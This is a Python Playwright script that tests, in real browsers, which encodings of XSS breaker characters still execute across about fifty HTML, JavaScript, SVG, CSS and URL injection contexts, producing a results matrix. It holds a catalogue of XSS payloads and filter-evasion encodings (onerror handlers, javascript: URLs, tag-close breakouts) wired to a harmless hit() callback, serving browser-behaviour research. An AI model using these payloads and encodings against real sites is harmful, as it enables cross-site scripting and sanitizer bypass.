"""Browser evidence for encoded reflections: which encodings of a breaker char come alive where.

Each case puts a payload into a context template, with the payload's breaker chars written in one
encoding and everything else raw, loads it in a real browser and records whether the payload ran.
The results back docs/encoding-matrix.md; rerun after a browser update or to add an engine.

Usage:
    python3 scripts/encfuzz.py [--engines chromium,firefox,webkit] [--contexts a,b] [--out DIR]

Needs Python Playwright and its browsers (`python3 -m playwright install chromium firefox`).
Writes DIR/encfuzz-<engine>.json and prints a Markdown summary of all engines.

Outcomes per case:
    EXEC  the payload called hit()
    DEC   the browser decoded the breaker (it appears raw in the probed value) but nothing ran
    LIT   the encoded form stayed as written
    ERR   a page script error and nothing ran (often a breakout that broke the syntax)
"""

import argparse
import asyncio
import html.entities
import json
import sys
from pathlib import Path

from playwright.async_api import Browser, Page, async_playwright

IMG = "<img src=x onerror=hit()>"
POST_IMG = IMG.replace("hit()", "parent.postMessage(1,'*')")
ON_MESSAGE = "<script>onmessage=()=>hit()</script>"
JS_SQ = "'-hit()-'"
JS_DQ = '"-hit()-"'
SCHEME = "javascript:hit()"

# name -> (template with REFLECT, payload, breaker chars, probe expression, click #t)
CONTEXTS: dict[str, tuple[str, str, str, str, bool]] = {
    "html_text": ("<div id=t>REFLECT</div>", IMG, "<", "t.innerHTML", False),
    "attr_dq": ('<img id=t src=x alt="REFLECT">', '"onerror="hit()', '"', "t.alt", False),
    "attr_sq": ("<img id=t src=x alt='REFLECT'>", "'onerror='hit()", "'", "t.alt", False),
    "attr_unq": ("<img id=t src=x alt=REFLECT>", "x onerror=hit()", " ", "t.alt", False),
    "attr_dq_tagclose": ('<div id=t title="REFLECT"></div>', '">' + IMG, '"', "t.title", False),
    "handler_sq_str": ("<img src=x onerror=\"window.a='REFLECT'\">", JS_SQ, "'", "window.a", False),
    "handler_dq_str": ("<img src=x onerror='window.a=\"REFLECT\"'>", JS_DQ, '"', "window.a", False),
    "handler_code": ('<img src=x onerror="window.a=REFLECT">', "1;hit()", ";", "window.a", False),
    "handler_line_comment": ('<img id=t src=x onerror="//REFLECT">', "\nhit()", "\n", "1", False),
    "jsurl_sq_str": ("<a id=t href=\"javascript:window.a='REFLECT'\">x</a>", JS_SQ, "'", "a", True),
    "jsurl_line_comment": ('<a id=t href="javascript://REFLECT">x</a>', "\nhit()", "\n", "1", True),
    "href_scheme": ('<a id=t href="REFLECT">x</a>', SCHEME, ":", "t.getAttribute('href')", True),
    "iframe_src_scheme": ('<iframe id=t src="REFLECT"></iframe>', SCHEME, ":", "1", False),
    "form_action_scheme": (
        '<form id=f action="REFLECT"><button id=t>x</button></form>',
        SCHEME,
        ":",
        "1",
        True,
    ),
    "button_formaction_scheme": (
        '<form><button id=t formaction="REFLECT">x</button></form>',
        SCHEME,
        ":",
        "1",
        True,
    ),
    "object_data_scheme": ('<object id=t data="REFLECT"></object>', SCHEME, ":", "1", False),
    "embed_src_scheme": ('<embed id=t src="REFLECT">', SCHEME, ":", "1", False),
    "meta_refresh_scheme": (
        '<meta http-equiv=refresh content="0;url=REFLECT">',
        SCHEME,
        ":",
        "1",
        False,
    ),
    "svg_a_href_scheme": (
        '<svg><a id=t href="REFLECT"><text y=20>x</text></a></svg>',
        SCHEME,
        ":",
        "1",
        True,
    ),
    "svg_xlink_href_scheme": (
        '<svg><a id=t xlink:href="REFLECT"><text y=20>x</text></a></svg>',
        SCHEME,
        ":",
        "1",
        True,
    ),
    "svg_animate_values_scheme": (
        '<svg><a id=t><animate attributeName=href values="REFLECT" fill=freeze />'
        "<text y=20>x</text></a></svg>",
        SCHEME,
        ":",
        "1",
        True,
    ),
    "svg_set_to_scheme": (
        '<svg><a id=t><set attributeName=href to="REFLECT" fill=freeze />'
        "<text y=20>x</text></a></svg>",
        SCHEME,
        ":",
        "1",
        True,
    ),
    "srcdoc_html": ('<iframe srcdoc="REFLECT"></iframe>', IMG, "<", "1", False),
    "srcdoc_nested_attr_sq": (
        "<iframe srcdoc=\"<img src=x alt='REFLECT'>\"></iframe>",
        "'onerror='hit()",
        "'",
        "1",
        False,
    ),
    "srcdoc_nested_script_str": (
        "<iframe srcdoc=\"<script>var a='REFLECT'</script>\"></iframe>",
        JS_SQ,
        "'",
        "1",
        False,
    ),
    "data_url_iframe": (
        ON_MESSAGE + '<iframe src="data:text/html,REFLECT"></iframe>',
        POST_IMG,
        "<",
        "1",
        False,
    ),
    "data_url_object": (
        ON_MESSAGE + '<object data="data:text/html,REFLECT"></object>',
        POST_IMG,
        "<",
        "1",
        False,
    ),
    "data_url_script_src": (
        "<script src=\"data:,window.a='REFLECT'\"></script>",
        JS_SQ,
        "'",
        "window.a",
        False,
    ),
    "script_sq_str": ("<script>var a='REFLECT';</script>", JS_SQ, "'", "window.a", False),
    "script_dq_str": ('<script>var a="REFLECT";</script>', JS_DQ, '"', "window.a", False),
    "script_tpl_interp": ("<script>var a=`REFLECT`;</script>", "${hit()}", "$", "window.a", False),
    "script_tpl_close": ("<script>var a=`REFLECT`;</script>", "`-hit()-`", "`", "window.a", False),
    "script_close": ("<script>var a='REFLECT';</script>", "</script>" + IMG, "<", "1", False),
    "script_line_comment": ("<script>//REFLECT\n</script>", "\nhit()", "\n", "1", False),
    "script_str_innerhtml": (
        "<div id=o></div><script>var a='REFLECT';o.innerHTML=a;</script>",
        IMG,
        "<",
        "window.a",
        False,
    ),
    "script_str_href_sink": (
        "<a id=t>x</a><script>var a='REFLECT';t.href=a;</script>",
        SCHEME,
        ":",
        "window.a",
        True,
    ),
    "script_str_eval": (
        "<script>var a='REFLECT';eval(\"var b='\"+a+\"'\");</script>",
        JS_SQ,
        "'",
        "window.a",
        False,
    ),
    "json_block_parse_innerhtml": (
        '<div id=o></div><script type=application/json id=j>{"a":"REFLECT"}</script>'
        "<script>window.a=JSON.parse(j.textContent).a;o.innerHTML=window.a;</script>",
        IMG,
        "<",
        "window.a",
        False,
    ),
    "json_block_close": (
        '<script type=application/json id=j>{"a":"REFLECT"}</script>',
        "</script>" + IMG,
        "<",
        "1",
        False,
    ),
    "svg_script_sq_str": (
        "<svg><script>var a='REFLECT';</script></svg>",
        JS_SQ,
        "'",
        "window.a",
        False,
    ),
    "svg_script_close": (
        "<svg><script>var a='REFLECT';</script></svg>",
        "</script>" + IMG,
        "<",
        "1",
        False,
    ),
    "svg_text": ("<svg><text id=t>REFLECT</text></svg>", IMG, "<", "t.textContent", False),
    "math_text": ("<math><mi id=t>REFLECT</mi></math>", IMG, "<", "t.textContent", False),
    "svg_style": ("<svg><style id=t>REFLECT</style></svg>", IMG, "<", "t.textContent", False),
    "style_close": ("<style id=t>REFLECT</style>", "</style>" + IMG, "<", "t.textContent", False),
    "style_attr_css_str": (
        "<div id=t style=\"background:url('REFLECT')\"></div>",
        "');color:rgb(255,0,0);x:('",
        "'",
        "getComputedStyle(t).color == 'rgb(255, 0, 0)' ? \"'\" : ''",
        False,
    ),
    "textarea_close": (
        "<textarea id=t>REFLECT</textarea>",
        "</textarea>" + IMG,
        "<",
        "t.value",
        False,
    ),
    "title_close": ("<title id=t>REFLECT</title>", "</title>" + IMG, "<", "t.textContent", False),
    "noscript_close": (
        "<noscript id=t>REFLECT</noscript>",
        "</noscript>" + IMG,
        "<",
        "t.textContent",
        False,
    ),
    "xmp_close": ("<xmp id=t>REFLECT</xmp>", "</xmp>" + IMG, "<", "t.textContent", False),
    "comment_close": ("<div id=t><!--REFLECT--></div>", "-->" + IMG, ">", "t.innerHTML", False),
    "dom_textcontent_innerhtml": (
        "<div id=s>REFLECT</div><div id=o></div><script>o.innerHTML=s.textContent;</script>",
        IMG,
        "<",
        "s.textContent",
        False,
    ),
    "dom_dataset_innerhtml": (
        '<div id=s data-x="REFLECT"></div><div id=o></div><script>o.innerHTML=s.dataset.x'
        ";</script>",
        IMG,
        "<",
        "s.dataset.x",
        False,
    ),
    "dom_input_value_innerhtml": (
        '<input id=s value="REFLECT"><div id=o></div><script>o.innerHTML=s.value;</script>',
        IMG,
        "<",
        "s.value",
        False,
    ),
}


def _entity_name(ch: str, with_semicolon: bool) -> str | None:
    names = [
        n for n, v in html.entities.html5.items() if v == ch and n.endswith(";") == with_semicolon
    ]
    return "&" + min(names, key=len) if names else None


def _url_hex(ch: str) -> str:
    return f"{ord(ch):02X}"


ENCODINGS = {
    "raw": lambda c: c,
    "url": lambda c: f"%{_url_hex(c)}",
    "url_x2": lambda c: f"%25{_url_hex(c)}",
    "url_x3": lambda c: f"%2525{_url_hex(c)}",
    "url_overlong": lambda c: f"%C0%{0x80 | ord(c):02X}",
    "url_iis_u": lambda c: f"%u00{_url_hex(c)}",
    "ent_named": lambda c: _entity_name(c, True),
    "ent_named_nosemi": lambda c: _entity_name(c, False),
    "ent_dec": lambda c: f"&#{ord(c)};",
    "ent_dec_pad": lambda c: f"&#{ord(c):07d};",
    "ent_dec_nosemi": lambda c: f"&#{ord(c)}",
    "ent_hex": lambda c: f"&#x{ord(c):x};",
    "ent_hex_upper": lambda c: f"&#X{_url_hex(c)};",
    "ent_hex_pad": lambda c: f"&#x{ord(c):07x};",
    "ent_hex_nosemi": lambda c: f"&#x{ord(c):x}",
    "ent_double": lambda c: "&amp;" + (_entity_name(c, True) or f"&#{ord(c)};")[1:],
    "ent_of_url": lambda c: f"&#37;{_url_hex(c)}",
    "url_of_ent": lambda c: f"%26%23{ord(c)}%3B",
    "js_hex": lambda c: f"\\x{ord(c):02x}",
    "js_u4": lambda c: f"\\u{ord(c):04x}",
    "js_ucb": lambda c: f"\\u{{{ord(c):x}}}",
    "js_oct": lambda c: f"\\{ord(c):o}",
    "js_oct3": lambda c: f"\\{ord(c):03o}",
    "css": lambda c: f"\\{ord(c):x} ",
    "ent_dec_octal_lookalike": lambda c: f"&#0{ord(c):o};",
}

ENTITY_FORMS = [
    "ent_named",
    "ent_named_nosemi",
    "ent_dec",
    "ent_dec_pad",
    "ent_dec_nosemi",
    "ent_hex",
    "ent_hex_upper",
    "ent_hex_pad",
    "ent_hex_nosemi",
]
JS_FORMS = ["js_hex", "js_u4", "js_ucb", "js_oct", "js_oct3"]


def build_case(ctx: str, encoding: str) -> tuple[str, str] | None:
    """Returns (the reflected text, the page body), or None when the encoding has no form."""
    template, payload, breakers, _, _ = CONTEXTS[ctx]
    parts = []
    for ch in payload:
        if ch not in breakers:
            parts.append(ch)
            continue
        form = ENCODINGS[encoding](ch)
        # No such form, or a CSS escape whose terminating space is itself a breaker.
        if form is None or (encoding == "css" and " " in breakers):
            return None
        parts.append(form)
    reflected = "".join(parts)
    return reflected, template.replace("REFLECT", reflected)


class Harness:
    """One browser page that records hit() calls and page errors for the current case."""

    def __init__(self, page: Page) -> None:
        self.page = page
        self.hit = False
        self.errors: list[str] = []

    @classmethod
    async def open(cls, browser: Browser) -> "Harness":
        harness = cls(await browser.new_page())
        await harness.page.expose_function("hit", harness._on_hit)
        harness.page.on("pageerror", lambda e: harness.errors.append(str(e)[:100]))
        await harness.page.route("**/*", _block_network)
        return harness

    async def _on_hit(self, *_args: object) -> None:
        self.hit = True

    async def run(self, ctx: str, encoding: str) -> dict[str, object]:
        built = build_case(ctx, encoding)
        if built is None:
            return {"ctx": ctx, "enc": encoding, "result": "N/A"}
        reflected, body = built
        _, _, breakers, probe, click = CONTEXTS[ctx]
        self.hit, self.errors = False, []
        await self.page.goto("about:blank")
        await self.page.set_content(
            f"<!doctype html><html><head><meta charset=utf-8></head><body>{body}</body></html>",
            wait_until="load",
        )
        if click:
            await self._click()
        await self.page.wait_for_timeout(120)
        seen = await self._probe(probe)
        return {
            "ctx": ctx,
            "enc": encoding,
            "reflected": reflected,
            "seen": seen[:120],
            "errors": self.errors[:2],
            "result": _outcome(self.hit, self.errors, seen, breakers, reflected),
        }

    async def _click(self) -> None:
        # dispatchEvent also activates SVG links, which have no click() method.
        script = (
            "document.getElementById('t').dispatchEvent("
            "new MouseEvent('click', {bubbles: true, cancelable: true}))"
        )
        try:
            await self.page.evaluate(script)
        except Exception as e:  # a javascript: navigation can tear down the context
            self.errors.append(f"click: {e}"[:100])

    async def _probe(self, probe: str) -> str:
        script = (
            f"(() => {{ try {{ return String({probe}); }} catch (e) {{ return 'ERR ' + e; }} }})()"
        )
        try:
            return await self.page.evaluate(script)
        except Exception as e:  # the document was replaced mid-case
            return f"EVAL_ERR {e}"


async def _block_network(route) -> None:  # noqa: ANN001 - Playwright Route
    if route.request.url.startswith("http"):
        await route.abort()
    else:
        await route.continue_()


def _outcome(hit: bool, errors: list[str], seen: str, breakers: str, reflected: str) -> str:
    if hit:
        return "EXEC"
    if errors:
        return "ERR"
    if any(b in seen for b in breakers) and reflected not in seen:
        return "DEC"
    return "LIT"


async def run_engine(engine_name: str, cases: list[tuple[str, str]], workers: int) -> dict:
    async with async_playwright() as p:
        browser = await getattr(p, engine_name).launch()
        version = browser.version
        queue: asyncio.Queue[tuple[str, str]] = asyncio.Queue()
        for case in cases:
            queue.put_nowait(case)
        results: list[dict[str, object]] = []

        async def worker() -> None:
            harness = await Harness.open(browser)
            while not queue.empty():
                ctx, encoding = queue.get_nowait()
                try:
                    results.append(await harness.run(ctx, encoding))
                except Exception as e:  # record and continue on a fresh page
                    results.append(
                        {
                            "ctx": ctx,
                            "enc": encoding,
                            "result": "HARNESS_ERR",
                            "errors": [str(e)[:150]],
                        }
                    )
                    await harness.page.close()
                    harness = await Harness.open(browser)

        await asyncio.gather(*(worker() for _ in range(workers)))
        await browser.close()
    order = {case: i for i, case in enumerate(cases)}
    results.sort(key=lambda r: order[(r["ctx"], r["enc"])])
    return {"engine": engine_name, "version": version, "results": results}


def _compress(encodings: list[str], missing: set[str]) -> str:
    """Names a whole entity or JS-escape family once when every form it has here is listed."""
    out = list(encodings)
    for group, label in ((ENTITY_FORMS, "all entity forms"), (JS_FORMS, "all JS escapes")):
        if all(e in out or e in missing for e in group):
            first = min(out.index(e) for e in group if e in out)
            out = [e for e in out if e not in group]
            out.insert(first, label)
    return ", ".join(out) or "-"


def markdown(runs: list[dict], contexts: list[str]) -> str:
    """A context table: what ran in every engine, and where the engines differ."""
    by_engine = {
        run["engine"]: {(r["ctx"], r["enc"]): r["result"] for r in run["results"]} for run in runs
    }
    engines = ", ".join(f"{r['engine']} {r['version']}" for r in runs)
    lines = [
        f"Engines: {engines}",
        "",
        "| Context | Runs (raw and encoded) | Decoded, inert | Engines differ |",
        "|---|---|---|---|",
    ]
    for ctx in contexts:
        live, inert, differ, missing = [], [], [], set()
        for encoding in ENCODINGS:
            seen = {engine: table.get((ctx, encoding)) for engine, table in by_engine.items()}
            if all(result == "N/A" for result in seen.values()):
                missing.add(encoding)
            ran = {engine for engine, result in seen.items() if result == "EXEC"}
            if ran and len(ran) < len(seen):
                differ.append(f"{encoding} ({'/'.join(sorted(ran))} only)")
            if ran:
                live.append(encoding)
            elif all(result == "DEC" for result in seen.values()):
                inert.append(encoding)
        cells = [f"`{ctx}`", _compress(live, missing), _compress(inert, missing)]
        cells.append(", ".join(differ) or "-")
        lines.append(f"| {' | '.join(cells)} |")
    return "\n".join(lines)


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--engines", default="chromium,firefox")
    parser.add_argument("--contexts", default=",".join(CONTEXTS))
    parser.add_argument("--out", default=".", type=Path)
    parser.add_argument("--workers", default=6, type=int)
    args = parser.parse_args()
    contexts = args.contexts.split(",")
    unknown = [c for c in contexts if c not in CONTEXTS]
    if unknown:
        sys.exit(f"unknown contexts: {unknown}; choose from {list(CONTEXTS)}")
    args.out.mkdir(parents=True, exist_ok=True)
    cases = [(ctx, encoding) for ctx in contexts for encoding in ENCODINGS]
    runs = []
    for engine in args.engines.split(","):
        run = asyncio.run(run_engine(engine, cases, args.workers))
        path = args.out / f"encfuzz-{engine}.json"
        path.write_text(json.dumps(run, indent=1))
        print(f"{engine} {run['version']}: {len(cases)} cases -> {path}", file=sys.stderr)
        runs.append(run)
    print(markdown(runs, contexts))


if __name__ == "__main__":
    main()
